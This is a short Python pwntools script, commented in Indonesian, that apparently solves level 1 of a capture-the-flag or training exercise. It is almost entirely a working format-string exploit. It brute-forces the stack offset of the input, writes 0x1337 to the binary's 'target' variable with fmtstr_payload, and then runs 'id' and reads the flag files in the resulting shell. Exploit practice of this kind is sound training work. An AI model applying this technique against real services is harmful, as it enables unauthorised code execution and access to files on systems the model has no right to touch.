#!/usr/bin/env python3
# SOLUSI LEVEL 1 — coba sendiri dulu sebelum intip!
# Konsep: cari offset arg kita -> fmtstr_payload tulis 0x1337 ke &target.
from pwn import *
context.log_level = 'warn'
exe = ELF('./level1', checksec=False)

def find_offset():
    for i in range(1, 20):
        p = process('./level1')
        p.recvuntil(b'> ')
        p.sendline(f'AAAAAAAA.%{i}$p'.encode())
        r = p.recvuntil(b'> ')
        p.close()
        if b'0x4141414141414141' in r:
            return i
    raise Exception('offset gak ketemu')

off = find_offset()
log.success(f'offset = {off}')

p = process('./level1')
p.recvuntil(b'> ')
p.sendline(fmtstr_payload(off, {exe.sym['target']: 0x1337}))
p.recvuntil(b'shell-mu:')
p.sendline(b'id; cat flag* 2>/dev/null; echo PWNED')
print(p.recvall(timeout=2).decode(errors='ignore'))
